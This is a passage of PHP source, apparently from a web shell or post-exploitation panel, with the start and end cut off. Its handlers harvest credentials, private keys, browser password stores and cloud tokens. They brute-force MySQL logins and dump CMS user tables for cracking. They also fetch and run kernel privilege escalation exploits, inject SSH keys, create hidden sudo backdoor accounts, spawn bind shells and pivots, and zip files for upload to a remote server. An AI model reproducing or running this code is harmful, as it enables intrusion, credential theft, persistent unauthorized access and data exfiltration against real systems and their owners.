            if ($content === false) { [$c2, $o2] = $armRun('cat ' . escapeshellarg($f) . ' 2>/dev/null'); $content = (string)$o2; }
            if ($content === '') continue;
            $out .= "== {$f} ==\n";
            foreach (explode("\n", $content) as $i => $ln) {
                if (preg_match($rx, $ln, $m)) { $hits++; $out .= "  L" . ($i + 1) . ": " . trim($ln) . "\n"; }
            }
            if (preg_match('/-----BEGIN [A-Z ]*PRIVATE KEY-----/', $content)) { $hits++; $out .= "  [!] PRIVATE KEY FILE\n"; }
            $out .= "\n";
            if (strlen($out) > 100000) { $out .= "...[truncated]\n"; break; }
        }
        $out .= str_repeat('-', 58) . "\n[+] Scan complete — {$hits} credential line(s) harvested from " . count($found) . " file(s)\n";
        $armDone($out);
    }

    // ---- 3. DATABASE DETECTOR ----
    case 'dbdetect': {
        $out = "DATABASE DETECTOR\n" . str_repeat('-', 58) . "\n";
        [$c, $o] = $armRun("ps aux 2>/dev/null | grep -E 'mysqld|postgres|mariadb|mongod|redis-server|sqlservr|oracle' | grep -v grep");
        $out .= "[*] DB processes:\n" . (trim((string)$o) === '' ? "    none detected\n" : (string)$o);
        [$c, $o] = $armRun("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null");
        $out .= "\n[*] DB listening sockets:\n";
        $anySock = false;
        foreach (explode("\n", (string)$o) as $ln) {
            if (preg_match('/:(3306|5432|27017|6379|1433|1521|11211|9200)\b/', $ln)) { $out .= "    > " . trim($ln) . "\n"; $anySock = true; }
        }
        if (!$anySock) $out .= "    none on standard DB ports\n";
        $cfgFiles = ['/var/www/html/wp-config.php', getcwd() . '/wp-config.php', getcwd() . '/../wp-config.php',
                     '/var/www/wp-config.php', '/var/www/html/configuration.php', getcwd() . '/configuration.php',
                     getcwd() . '/.env', '/var/www/html/.env', '/etc/mysql/debian.cnf',
                     getenv('HOME') . '/.my.cnf', '/root/.my.cnf'];
        $out .= "\n[*] Config files with DB credentials:\n";
        $anyCfg = false;
        foreach ($cfgFiles as $cf) {
            if (@is_readable($cf)) {
                $anyCfg = true;
                $txt = (string)@file_get_contents($cf);
                $u  = preg_match("/(?:DB_USER|['\"]user['\"]|username)['\"]?\s*[,=]\s*['\"]([^'\"]+)/i", $txt, $m) ? $m[1] : '?';
                $pw = preg_match("/(?:DB_PASSWORD|['\"]password['\"])\s*[,=]?\s*['\"]?([^'\"\n]{0,60})/i", $txt, $m) ? $m[1] : '?';
                $h  = preg_match("/(?:DB_HOST|['\"]host['\"])\s*[,=]\s*['\"]([^'\"]+)/i", $txt, $m) ? $m[1] : '?';
                $d  = preg_match("/(?:DB_NAME|['\"]database['\"]|['\"]db['\"])\s*[,=]\s*['\"]([^'\"]+)/i", $txt, $m) ? $m[1] : '?';
                $out .= "    > {$cf}\n      host={$h} user={$u} pass={$pw} db={$d}\n";
            } elseif (rootExists($cf)) {
                $anyCfg = true;
                [$c3, $o3] = $armRun('cat ' . escapeshellarg($cf) . ' 2>/dev/null | grep -iE "pass|user|host|database" | head -8');
                if (trim((string)$o3) !== '') $out .= "    > {$cf} (root-mode read)\n" . $o3;
            }
        }
        if (!$anyCfg) $out .= "    none found\n";
        $out .= "\n[*] Default credential login attempts (MySQL @localhost):\n";
        if (!class_exists('mysqli')) {
            $out .= "    mysqli extension not available — cannot test\n";
        } else {
            $tries = [['root','root'],['root',''],['root','password'],['root','toor'],['admin','admin'],
                      ['mysql','mysql'],['test','test'],['root','mysql'],['root','123456']];
            $dbUp = false;
            foreach ($tries as [$tu, $tp]) {
                $m = @mysqli_init();
                if (!$m) break;
                @mysqli_options($m, MYSQLI_OPT_CONNECT_TIMEOUT, 2);
                $link = @mysqli_real_connect($m, '127.0.0.1', $tu, $tp, null, 3306);
                if ($link) {
                    $dbUp = true;
                    $out .= "    [++] LOGIN OK — user='{$tu}' pass='{$tp}'\n";
                    $dbs = @$m->query('SHOW DATABASES');
                    if ($dbs) { $out .= "        databases: "; while ($r = $dbs->fetch_row()) $out .= $r[0] . ' '; $out .= "\n"; }
                    mysqli_close($m);
                    break;
                }
                mysqli_close($m);
            }
            if (!$dbUp) $out .= "    all default attempts failed (DB down / hardened)\n";
        }
        $out .= "\n[+] Detection complete. Use DB QUERY tool to interact.\n";
        $armDone($out);
    }

    // ---- 4. DB QUERY BOX ----
    case 'dbquery': {
        $host = $armP('host', 'localhost');
        $user = $armP('user', 'root');
        $pass = (string)($P['pass'] ?? '');
        $db   = $armP('db');
        $sql  = $armP('query');
        if ($sql === '') $armErr('empty query');
        if (!class_exists('mysqli')) $armErr('mysqli extension not available on this server');
        $m = @mysqli_init();
        if (!$m) $armErr('mysqli init failed');
        @mysqli_options($m, MYSQLI_OPT_CONNECT_TIMEOUT, 3);
        if (!@mysqli_real_connect($m, $host === '' ? 'localhost' : $host, $user, $pass, $db === '' ? null : $db, 3306))
            $armErr('connect failed: ' . (string)mysqli_connect_error());
        $m->set_charset('utf8');
        $res = @$m->query($sql);
        if ($res === false) $armErr('query error: ' . (string)$m->error);
        $out = "QUERY OK: {$sql}\n" . str_repeat('-', 58) . "\n";
        if ($res === true) {
            $out .= "affected rows: {$m->affected_rows}\n";
        } else {
            $first = $res->fetch_assoc();
            $cols = $first === null ? [] : array_keys($first);
            $out .= sprintf("%-4s %s\n", '#', implode(' | ', $cols));
            $rows = 0;
            if ($first !== null) { $rows = 1; $out .= sprintf("%-4s %s\n", 1, implode(' | ', array_map('strval', array_values($first)))); }
            while ($r = $res->fetch_assoc()) {
                $rows++;
                $out .= sprintf("%-4s %s\n", $rows, implode(' | ', array_map('strval', array_values($r))));
                if ($rows >= 200) { $out .= "... [capped at 200 rows]\n"; break; }
            }
            $out .= str_repeat('-', 58) . "\n[+] {$rows} row(s)\n";
        }
        mysqli_close($m);
        $armDone($out);
    }

    // ---- 5. NETWORK RECON ----
    case 'netrecon': {
        $out = "NETWORK RECON\n" . str_repeat('-', 58) . "\n";
        $sections = [
            'ARP TABLE'      => "ip neigh 2>/dev/null || arp -a 2>/dev/null",
            'ROUTES'         => "ip route 2>/dev/null || route -n 2>/dev/null",
            'DNS CONFIG'     => "cat /etc/resolv.conf 2>/dev/null",
            'LISTENING'      => "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null",
            'PUBLIC IP'      => "curl -s --max-time 4 ifconfig.me 2>/dev/null || wget -qO- -T 4 ifconfig.me 2>/dev/null",
            'FIREWALL'       => "iptables -L -n 2>/dev/null | head -30",
        ];
        foreach ($sections as $t => $cmd) {
            [$c, $o] = $armRun($cmd);
            $o = trim((string)$o);
            $out .= "\n[{$t}]\n" . ($o === '' ? "  (unavailable)\n" : $o . "\n");
        }
        $armDone($out);
    }

    // ---- 5b. PING SWEEP ----
    case 'pingsweep': {
        $subnet = $armP('subnet');
        if (!preg_match('/^\d{1,3}\.\d{1,3}\.\d{1,3}$/', $subnet)) $armErr('invalid subnet (format: 192.168.1)');
        [$c, $o] = $armRun('command -v nmap');
        if (trim((string)$o) !== '') {
            [$c, $o] = $armRun('nmap -sn -T4 ' . escapeshellarg($subnet . '.0/24') . ' 2>/dev/null');
            $armDone("PING SWEEP (nmap) — {$subnet}.0/24\n" . str_repeat('-', 58) . "\n" . (string)$o);
        }
        [$c, $o] = $armRun('for i in $(seq 1 254); do (ping -c1 -W1 ' . escapeshellarg($subnet) . '.$i >/dev/null 2>&1 && echo "' . $subnet . '.$i UP") & done; wait');
        $live = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
        $out = "PING SWEEP — {$subnet}.0/24 (parallel ping)\n" . str_repeat('-', 58) . "\n";
        foreach ($live as $l) $out .= "  [+] {$l}\n";
        $out .= str_repeat('-', 58) . "\n[+] " . count($live) . " live host(s)\n";
        $armDone($out);
    }

    // ---- 6. AUTO PRIVESC EXPLOITER ----
    case 'privesc_exploit': {
        [$c, $o] = $armRun('uname -r');
        $kernel = trim((string)$o);
        [$c, $o] = $armRun('command -v pkexec gcc curl wget 2>/dev/null; ls -la /usr/bin/pkexec 2>/dev/null');
        $toolsAvail = trim((string)$o);
        [$c, $o] = $armRun('id');
        $curId = trim((string)$o);
        if ($armP('mode') !== 'run') {
            $suggestions = [];
            if (strpos($toolsAvail, 'pkexec') !== false) {
                $suggestions['PwnKit (CVE-2021-4034)'] = "curl -sL https://github.com/ly4k/PwnKit/raw/main/PwnKit -o /tmp/.pk; chmod +x /tmp/.pk; /tmp/.pk; id";
            }
            if (preg_match('/^5\.(8|9|1[0-6])\./', $kernel)) {
                $suggestions['DirtyPipe (CVE-2022-0847)'] = "curl -sL https://raw.githubusercontent.com/Arinerron/CVE-2022-0847-Exploit/main/exploit.c -o /tmp/dp.c; gcc -w /tmp/dp.c -o /tmp/dp; /tmp/dp; id";
            }
            if (preg_match('/^2\.6\./', $kernel) || preg_match('/^3\./', $kernel) || preg_match('/^4\.([0-7]|8)\./', $kernel)) {
                $suggestions['DirtyCow (CVE-2016-5195)'] = "curl -sL https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c -o /tmp/dc.c; gcc -pthread /tmp/dc.c -o /tmp/dc -lcrypt; /tmp/dc; id";
            }
            $out = "AUTO PRIVESC EXPLOITER\n" . str_repeat('-', 58) . "\n"
                 . "[*] kernel: {$kernel}\n[*] current: {$curId}\n[*] tools: " . str_replace("\n", ' · ', $toolsAvail) . "\n\n";
            foreach ($suggestions as $name => $cmd) $out .= "> {$name}\n  cmd: {$cmd}\n";
            if (count($suggestions) === 0) $out .= "> No auto-match — check privesc scan + write custom command\n";
            $out .= "\nNote: downloads need outbound internet. Fill command, set mode=RUN, press GO.\n";
            $armDone($out, ['kernel' => $kernel, 'suggestions' => $suggestions]);
        }
        $cmd = $armP('cmd');
        if ($cmd === '') $armErr('empty command');
        if (!$confirm) $armAsk(['action' => 'EXECUTE PRIVESC EXPLOIT', 'command' => $cmd,
                                'warning' => 'Executes a privilege escalation exploit on this server.']);
        [$c, $o] = $armRun($cmd);
        [$c2, $o2] = $armRun('id');
        $out = "EXPLOIT EXECUTED\n" . str_repeat('-', 58) . "\n" . (string)$o . "\n" . str_repeat('-', 58) . "\n"
             . "VERIFY: " . trim((string)$o2) . "\n"
             . (preg_match('/uid=0\(/', (string)$o2) ? "[+++] ROOT ACHIEVED — uid 0\n" : "[i] not root yet — try another vector\n");
        $armDone($out);
    }

    // ---- 7. BROWSER PASSWORD LOOT ----
    case 'browserdump': {
        $homes = [getenv('HOME') ?: '/root', '/root', '/home'];
        [$c, $o] = $armRun('ls -d /home/* 2>/dev/null');
        foreach (array_filter(array_map('trim', explode("\n", (string)$o))) as $h) $homes[] = $h;
        $homes = array_unique(array_filter($homes));
        [$c, $o] = $armRun('find ' . implode(' ', array_map('escapeshellarg', $homes)) . ' -maxdepth 6 -type f \( -name "logins.json" -o -name "key4.db" -o -name "key3.db" -o -name "Login Data" -o -name "Login Data for Account" -o -name "Web Data" \) 2>/dev/null | head -100');
        $files = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
        $out = "BROWSER CREDENTIAL LOOT\n" . str_repeat('-', 58) . "\n";
        if (count($files) === 0) { $out .= "[x] No browser credential stores found (try ROOT MODE for other users)\n"; $armDone($out); }
        $lootDir = getcwd() . '/.sniper-loot/browser-' . date('Ymd-His');
        if (!@mkdir($lootDir, 0755, true) && !is_dir($lootDir)) $armErr('cannot create loot dir: ' . $lootDir);
        $copied = 0;
        $lootFiles = [];
        foreach ($files as $i => $f) {
            $dest = $lootDir . '/loot' . str_pad((string)$i, 3, '0', STR_PAD_LEFT) . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', basename(dirname($f))) . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', basename($f));
            $ok = @copy($f, $dest);
            if (!$ok && rootModeOn()) { [$c2, $o2] = sudoRun('cp ' . escapeshellarg($f) . ' ' . escapeshellarg($dest) . ' 2>/dev/null'); $ok = ($c2 === 0); }
            $out .= ($ok ? '  [+] ' : '  [x] ') . $f . "\n";
            if ($ok) { $copied++; $lootFiles[] = ['path' => $dest, 'size' => (int)@filesize($dest), 'src' => $f]; }
        }
        $out .= str_repeat('-', 58) . "\n[+] {$copied}/" . count($files) . " files copied to: {$lootDir}\n"
             . "Offline crack: firefox -> firepwd | chrome -> hashcat -m 32000\n";
        $out .= "Use the DOWNLOAD buttons below to grab each loot file directly.\n";
        $armDone($out, ['loot_dir' => $lootDir, 'files' => $lootFiles]);
    }

    // ---- 8. CLOUD CREDENTIALS ----
    case 'cloudcreds': {
        $out = "CLOUD CREDENTIALS GRABBER\n" . str_repeat('-', 58) . "\n";
        $out .= "[*] Cloud env variables:\n";
        $foundEnv = 0;
        foreach (array_keys(array_merge($_ENV, $_SERVER)) as $k) {
            if (preg_match('/^(AWS|AZURE|GOOGLE|GCP|GITHUB|OPENAI|STRIPE|SENDGRID|TWILIO|MAIL_|DB_|MYSQL)/i', (string)$k)) {
                $v = (string)($_ENV[$k] ?? $_SERVER[$k] ?? '');
                $out .= "  {$k} = " . (strlen($v) > 80 ? substr($v, 0, 80) . '...' : $v) . "\n";
                $foundEnv++;
            }
        }
        if ($foundEnv === 0) $out .= "  none\n";
        $cf = [getenv('HOME') . '/.aws/credentials', getenv('HOME') . '/.aws/config', '/root/.aws/credentials',
               getenv('HOME') . '/.config/gcloud/credentials.db', getenv('HOME') . '/.azure/accessTokens.json',
               getenv('HOME') . '/.kube/config',
               '/var/run/secrets/kubernetes.io/serviceaccount/token',
               '/var/run/secrets/kubernetes.io/serviceaccount/namespace'];
        $out .= "\n[*] Credential files:\n";
        foreach ($cf as $f) {
            if (@is_readable($f)) {
                $txt = (string)@file_get_contents($f);
                $out .= "  [+] {$f} (" . strlen($txt) . " bytes)\n";
                foreach (explode("\n", $txt) as $ln) if (preg_match('/aws_|secret|token|password|key/i', $ln)) $out .= "      " . trim($ln) . "\n";
            }
        }
        $out .= "\n[*] Instance metadata endpoints:\n";
        $mdTry = function (string $url, array $hdr = []): string {
            $ctx = @stream_context_create(['http' => ['timeout' => 3, 'method' => 'GET', 'header' => implode("\r\n", $hdr), 'ignore_errors' => true]]);
            $r = @file_get_contents($url, false, $ctx);
            return ($r === false || $r === '') ? '' : substr((string)$r, 0, 600);
        };
        $aws = $mdTry('http://169.254.169.254/latest/meta-data/');
        $out .= ($aws !== '') ? "  [++] AWS IMDSv1 REACHABLE:\n" . $aws . "\n" : "  [x] AWS metadata not reachable\n";
        $gcp = $mdTry('http://metadata.google.internal/computeMetadata/v1/', ['Metadata-Flavor: Google']);
        $out .= ($gcp !== '') ? "  [++] GCP metadata REACHABLE:\n" . $gcp . "\n" : "  [x] GCP metadata not reachable\n";
        $az = $mdTry('http://169.254.169.254/metadata/instance?api-version=2021-02-01', ['Metadata: true']);
        $out .= ($az !== '') ? "  [++] AZURE metadata REACHABLE:\n" . $az . "\n" : "  [x] Azure metadata not reachable\n";
        $out .= "\n[+] Cloud grab complete.\n";
        $armDone($out);
    }

    // ---- 9. CMS TOOLKIT ----
    case 'cmstoolkit': {
        $action = $armP('action', 'find');
        if ($action === 'find') {
            $roots = [getcwd(), dirname(getcwd()), '/var/www', '/var/www/html', '/usr/share/nginx/html', '/srv/http', '/opt/lampp/htdocs'];
            [$c, $o] = $armRun('find ' . implode(' ', array_map('escapeshellarg', $roots)) . ' -maxdepth 4 -type f \( -name "wp-config.php" -o -name "configuration.php" -o -name "settings.php" -o -name ".env" \) 2>/dev/null | head -50');
            $files = array_values(array_unique(array_filter(array_map('trim', explode("\n", (string)$o)))));
            $out = "CMS TOOLKIT — config discovery\n" . str_repeat('-', 58) . "\n";
            $cmsList = [];
            foreach ($files as $f) {
                $cms = 'unknown';
                if (strpos($f, 'wp-config.php') !== false) $cms = 'WordPress';
                elseif (strpos($f, 'configuration.php') !== false) $cms = 'Joomla';
                elseif (strpos($f, 'settings.php') !== false) $cms = 'Drupal';
                elseif (substr($f, -4) === '.env') $cms = 'Laravel';
                $out .= "  > [{$cms}] {$f}\n";
                $cmsList[] = ['path' => $f, 'cms' => $cms];
            }
            if (count($files) === 0) $out .= "  [x] no CMS configs found in standard roots\n";
            $out .= "\n[+] found " . count($files) . " config(s). Set action=DUMP + path to extract users.\n";
            $armDone($out, ['cms' => $cmsList]);
        }
        if ($action === 'dump') {
            $path = $armP('path');
            if ($path === '' || !@file_exists($path)) $armErr('config path not readable: ' . $path);
            $txt = (string)@file_get_contents($path);
            $h  = preg_match("/define\(\s*'DB_HOST'\s*,\s*'([^']+)'/i", $txt, $m) ? $m[1] : (preg_match("/public \\\$host = '([^']+)'/i", $txt, $m) ? $m[1] : 'localhost');
            $u  = preg_match("/define\(\s*'DB_USER'\s*,\s*'([^']+)'/i", $txt, $m) ? $m[1] : (preg_match("/public \\\$user = '([^']+)'/i", $txt, $m) ? $m[1] : '');
            $pw = preg_match("/define\(\s*'DB_PASSWORD'\s*,\s*'([^']*)'/i", $txt, $m) ? $m[1] : (preg_match("/public \\\$password = '([^']*)'/i", $txt, $m) ? $m[1] : '');
            $db = preg_match("/define\(\s*'DB_NAME'\s*,\s*'([^']+)'/i", $txt, $m) ? $m[1] : (preg_match("/public \\\$db = '([^']+)'/i", $txt, $m) ? $m[1] : '');
            $pfx = preg_match("/table_prefix'\s*,\s*'([^']+)'/i", $txt, $m) ? $m[1] : (preg_match("/public \\\$dbprefix = '([^']+)'/i", $txt, $m) ? $m[1] : '');
            $out = "CMS DB DUMP — {$path}\n" . str_repeat('-', 58) . "\n"
                 . "host={$h} user={$u} db={$db} prefix='{$pfx}'\n\n";
            if (!class_exists('mysqli')) { $out .= "mysqli unavailable — cannot connect\n"; $armDone($out); }
            $m2 = @mysqli_init();
            @mysqli_options($m2, MYSQLI_OPT_CONNECT_TIMEOUT, 3);
            if (!@mysqli_real_connect($m2, $h, $u, $pw, $db)) $armErr('DB connect failed: ' . (string)mysqli_connect_error());
            $tables = ['wp_users' => 'user_login, user_pass, user_email', $pfx . 'users' => 'username, password, email', 'users' => 'name, pass, mail'];
            $dumped = false;
            foreach ($tables as $tb => $cols) {
                if ($tb === 'users' || $tb === '') continue;
                $r = @$m2->query("SELECT * FROM `{$tb}` LIMIT 100");
                if ($r && $r->num_rows > 0) {
                    $dumped = true;
                    $out .= "== TABLE: {$tb} ==\n";
                    while ($row = $r->fetch_assoc()) $out .= '  ' . implode(' | ', array_map('strval', array_values($row))) . "\n";
                    $out .= "\n";
                }
            }
            if (!$dumped) {
                $r = @$m2->query('SHOW TABLES');
                $out .= "user tables not found — all tables:\n";
                if ($r) while ($row = $r->fetch_row()) $out .= '  ' . $row[0] . "\n";
            }
            mysqli_close($m2);
            $out .= "\n[+] crack: hashcat -m 400 hashes rockyou.txt (phppass) | -m 3200 (bcrypt)\n";
            $armDone($out);
        }
        $armErr('unknown action');
    }

    // ---- 10. SSH KEY INJECTOR ----
    case 'sshinject': {
        $pubkey = $armP('pubkey');
        $target = $armP('user');
        if ($pubkey === '' || !preg_match('/^(ssh-(rsa|ed25519|dss)|ecdsa-sha2-\S+)\s+\S+/', $pubkey)) $armErr('invalid public key (format: ssh-ed25519 AAAA... you@box)');
        if (!$confirm) {
            $who = ($target === '' || $target === 'current') ? 'current user (' . get_current_user() . ')' : $target;
            $armAsk(['action' => 'SSH KEY INJECTION', 'target user' => $who,
                     'key' => substr($pubkey, 0, 60) . '...',
                     'warning' => 'Appends your public key to authorized_keys — persistent SSH access for that user.']);
        }
        if ($target !== '' && $target !== 'current') {
            $home = ($target === 'root') ? '/root' : '/home/' . $target;
            $dir = $home . '/.ssh';
            if (!rootModeOn() && $target !== get_current_user()) $armErr("injecting for user '{$target}' needs ROOT MODE — unlock it first");
            $cmds = 'mkdir -p ' . escapeshellarg($dir) . '; chmod 700 ' . escapeshellarg($dir) . '; '
                  . 'grep -qF ' . escapeshellarg($pubkey) . ' ' . escapeshellarg($dir . '/authorized_keys') . ' 2>/dev/null || echo ' . escapeshellarg($pubkey) . ' >> ' . escapeshellarg($dir . '/authorized_keys') . '; '
                  . 'chmod 600 ' . escapeshellarg($dir . '/authorized_keys') . '; chown -R ' . escapeshellarg($target) . ': ' . escapeshellarg($dir) . ' 2>/dev/null; echo INJECTED_OK';
            [$c, $o] = rootModeOn() ? sudoRun($cmds) : [0, $armSafe($cmds)];
            $armDone("SSH key injected for '{$target}'.\n" . trim((string)$o) . "\nauthorized_keys: {$dir}/authorized_keys\nLogin: ssh {$target}@host\n");
        } else {
            $home = getenv('HOME') ?: ('/home/' . get_current_user());
            $dir = $home . '/.ssh';
            if (!is_dir($dir)) @mkdir($dir, 0700, true);
            $ak = $dir . '/authorized_keys';
            $existing = @file_get_contents($ak);
            if ($existing !== false && strpos($existing, $pubkey) !== false) $armDone("Key already present in {$ak} — nothing to do.");
            $r = @file_put_contents($ak, $pubkey . "\n", FILE_APPEND | LOCK_EX);
            @chmod($ak, 0600);
            if ($r === false) $armErr('write failed: ' . $ak . ' (try ROOT MODE)');
            $armDone("SSH key injected.\nauthorized_keys: {$ak}\nLogin: ssh " . get_current_user() . '@' . php_uname('n') . "\n");
        }
    }

    // ---- 11. NEW USER CREATOR ----
    case 'adduser': {
        $user = $armP('username');
        $pass = (string)($P['password'] ?? '');
        $withSudo = !empty($P['sudo']);
        if (!preg_match('/^[a-z_][a-z0-9_\-]{0,31}$/', $user)) $armErr('invalid username');
        if ($pass === '') $armErr('empty password');
        if (!rootModeOn()) $armErr('ROOT MODE required — unlock root mode first (sudo password)');
        if (!$confirm) $armAsk(['action' => 'CREATE BACKDOOR USER', 'username' => $user,
                                'sudo access' => $withSudo ? 'YES (NOPASSWD)' : 'no',
                                'warning' => 'Creates a new OS account — persistent access. Use a stealthy name.']);
        [$c1, $o1] = sudoRun('useradd -m -s /bin/bash ' . escapeshellarg($user) . ' 2>&1 || echo USER_EXISTS');
        [$c2, $o2] = sudoRun('echo ' . escapeshellarg($user . ':' . $pass) . ' | chpasswd 2>&1 && echo PASSWD_OK');
        if ($withSudo) {
            sudoRun('usermod -aG sudo ' . escapeshellarg($user) . ' 2>/dev/null');
            sudoRun('echo ' . escapeshellarg($user . ' ALL=(ALL) NOPASSWD:ALL') . ' >> /etc/sudoers');
        }
        $out = "USER CREATION — {$user}\n" . str_repeat('-', 58) . "\n"
             . "useradd: " . trim((string)$o1) . "\nchpasswd: " . trim((string)$o2) . "\n"
             . ($withSudo ? "sudoers: NOPASSWD entry appended\n" : '')
             . "\n[+] Login: su - {$user}  ·  ssh {$user}@host\n";
        $armDone($out);
    }

    // ---- 12. BIND SHELL ----
    case 'bindshell': {
        $port = (int)$armP('port', '4444');
        if ($port <= 0 || $port > 65535) $armErr('invalid port');
        if ($port < 1024 && !rootModeOn()) $armErr('ports <1024 need ROOT MODE');
        if (!$confirm) $armAsk(['action' => 'START BIND SHELL', 'listen port' => (string)$port,
                                'warning' => 'Spawns a background shell listener. Connect later with: nc <server-ip> ' . $port]);
        [$c, $o] = $armRun('command -v socat ncat nc 2>/dev/null');
        $has = (string)$o;
        if (strpos($has, 'socat') !== false) {
            $cmd = 'nohup socat TCP-LISTEN:' . $port . ',reuseaddr,fork EXEC:"/bin/sh -i" >/dev/null 2>&1 & echo SPAWNED';
        } elseif (strpos($has, 'ncat') !== false) {
            $cmd = 'nohup ncat -lk ' . $port . ' -e /bin/sh >/dev/null 2>&1 & echo SPAWNED';
        } elseif (strpos($has, 'nc') !== false) {
            $cmd = 'nohup sh -c \'rm -f /tmp/.bf;mkfifo /tmp/.bf;cat /tmp/.bf|/bin/sh -i 2>&1|nc -lvp ' . $port . ' >/tmp/.bf\' >/dev/null 2>&1 & echo SPAWNED';
        } else {
            $armErr('no socat/ncat/nc available on target');
        }
        [$c2, $o2] = rootModeOn() ? sudoRun($cmd) : [0, $armSafe($cmd)];
        usleep(500000);
        [$c3, $o3] = $armRun('ss -tlnp 2>/dev/null | grep ":' . $port . ' " || echo NOT_LISTENING_YET');
        [$c4, $o4] = $armRun('hostname -I 2>/dev/null || ip -4 addr 2>/dev/null | grep -oP "(?<=inet\\s)\\d+(\\.\\d+){3}"');
        $out = "BIND SHELL — port {$port}\n" . str_repeat('-', 58) . "\nspawn: " . trim((string)$o2)
             . "\nlistener: " . trim((string)$o3)
             . "\n\n[+] CONNECT FROM YOUR BOX:\n    nc " . trim((string)$o4) . " {$port}\n";
        $armDone($out);
    }

    // ---- 13. TCP RELAY / PIVOT ----
    case 'socksrelay': {
        $lport = (int)$armP('listen_port', '1080');
        $thost = $armP('target_host');
        $tport = (int)$armP('target_port', '80');
        if ($thost === '' || !preg_match('/^[a-zA-Z0-9._\-]+$/', $thost)) $armErr('invalid target host');
        if ($lport <= 0 || $tport <= 0 || $lport > 65535 || $tport > 65535) $armErr('invalid ports');
        if (!$confirm) $armAsk(['action' => 'START TCP RELAY (PIVOT)',
                                'listen' => "0.0.0.0:{$lport}", 'forwards to' => "{$thost}:{$tport}",
                                'warning' => 'Spawns background relay — reach internal services from outside.']);
        [$c, $o] = $armRun('command -v socat ncat 2>/dev/null');
        $has = (string)$o;
        if (strpos($has, 'socat') !== false) {
            $cmd = 'nohup socat TCP-LISTEN:' . $lport . ',reuseaddr,fork TCP:' . escapeshellarg($thost . ':' . $tport) . ' >/dev/null 2>&1 & echo RELAY_SPAWNED';
        } elseif (strpos($has, 'ncat') !== false) {
            $cmd = 'nohup ncat -lk ' . $lport . ' -c "ncat ' . escapeshellarg($thost) . ' ' . $tport . '" >/dev/null 2>&1 & echo RELAY_SPAWNED';
        } else {
            $armErr('no socat/ncat on target — upload chisel for full SOCKS pivot');
        }
        [$c2, $o2] = rootModeOn() ? sudoRun($cmd) : [0, $armSafe($cmd)];
        $out = "TCP RELAY (PIVOT)\n" . str_repeat('-', 58) . "\n0.0.0.0:{$lport} --> {$thost}:{$tport}\n"
             . trim((string)$o2) . "\n\n[+] From your box: nc TARGET_IP {$lport}\n"
             . "Full SOCKS5 alternative: chisel server -p 8000 --reverse (your box) + chisel client\n";
        $armDone($out);
    }

    // ---- 14. HTTP REQUEST (SSRF PIVOT) ----
    case 'httpreq': {
        $url = $armP('url');
        $method = strtoupper($armP('method', 'GET'));
        $body = (string)($P['body'] ?? '');
        $headers = trim((string)($P['headers'] ?? ''));
        if (!preg_match('#^https?://#i', $url)) $armErr('url must start with http:// or https://');
        if (!in_array($method, ['GET', 'POST', 'PUT', 'DELETE', 'HEAD', 'OPTIONS', 'PATCH'], true)) $armErr('bad method');
        $hdrArr = [];
        if ($headers !== '') foreach (explode("\n", $headers) as $hl) { $hl = trim($hl); if ($hl !== '') $hdrArr[] = $hl; }
        $t0 = microtime(true);
        $status = 0; $respHeaders = ''; $respBody = ''; $code = 0; $err = '';
        if (function_exists('curl_init')) {
            $ch = curl_init($url);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true, CURLOPT_HEADER => true, CURLOPT_TIMEOUT => 20,
                CURLOPT_FOLLOWLOCATION => true, CURLOPT_MAXREDIRS => 4, CURLOPT_CUSTOMREQUEST => $method,
                CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
                CURLOPT_HTTPHEADER => $hdrArr ?: ['Accept: */*'],
            ]);
            if ($body !== '') curl_setopt($ch, CURLOPT_POSTFIELDS, $body);
            $raw = curl_exec($ch);
            if ($raw === false) { $e = curl_error($ch); curl_close($ch); $armErr('curl error: ' . $e); }
            $hsize = (int)curl_getinfo($ch, CURLINFO_HEADER_SIZE);
            $respHeaders = (string)substr((string)$raw, 0, $hsize);
            $respBody = (string)substr((string)$raw, $hsize);
            $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
        } else {
            $opts = ['http' => ['timeout' => 20, 'method' => $method, 'ignore_errors' => true,
                'header' => implode("\r\n", $hdrArr) . "\r\n"]];
            if ($body !== '' && in_array($method, ['POST', 'PUT', 'PATCH'], true)) $opts['http']['content'] = $body;
            $ctx = @stream_context_create($opts);
            $r = @file_get_contents($url, false, $ctx);
            $respBody = ($r === false) ? '' : (string)$r;
            $respHeaders = implode("\n", array_map('strval', $http_response_header ?? []));
            if (preg_match('#HTTP/\S+\s+(\d{3})#', $respHeaders, $m)) $code = (int)$m[1];
        }
        $ms = (int)((microtime(true) - $t0) * 1000);
        $out = "HTTP {$method} {$url}  -->  {$code} ({$ms}ms)\n" . str_repeat('-', 58) . "\n"
             . trim($respHeaders) . "\n" . str_repeat('-', 58) . "\n" . $respBody . "\n";
        $armDone($out);
    }

    // ---- 15. DATA EXFILTRATOR ----
    case 'exfil': {
        $path = $armP('path');
        $dest = $armP('url');
        if ($path === '' || $dest === '') $armErr('path and destination URL required');
        if (!@file_exists($path) && !rootExists($path)) $armErr('path not found: ' . $path);
        if (!preg_match('#^https?://#i', $dest)) $armErr('destination must be http(s) URL (e.g. webhook.site)');
        if (!$confirm) {
            $size = @is_file($path) ? formatBytesHelper((int)@filesize($path)) : 'dir';
            $armAsk(['action' => 'EXFILTRATE DATA', 'packaging' => $path . ' -> zip', 'send to' => $dest,
                     'approx size' => (string)$size,
                     'warning' => 'Zips the target and uploads it to a remote server you control.']);
        }
        $zip = sys_get_temp_dir() . '/.sniper-exfil-' . substr(md5((string)mt_rand()), 0, 8) . '.zip';
        @unlink($zip);
        if (class_exists('ZipArchive')) {
            $z = new ZipArchive();
            if ($z->open($zip, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) $armErr('cannot create zip');
            if (@is_dir($path)) {
                $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($path, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY);
                $n = 0;
                foreach ($it as $f) { if ($n++ > 3000) break; $z->addFile((string)$f, substr((string)$f, strlen(rtrim($path, '/')) + 1)); }
            } else {
                $z->addFile($path, basename($path));
            }
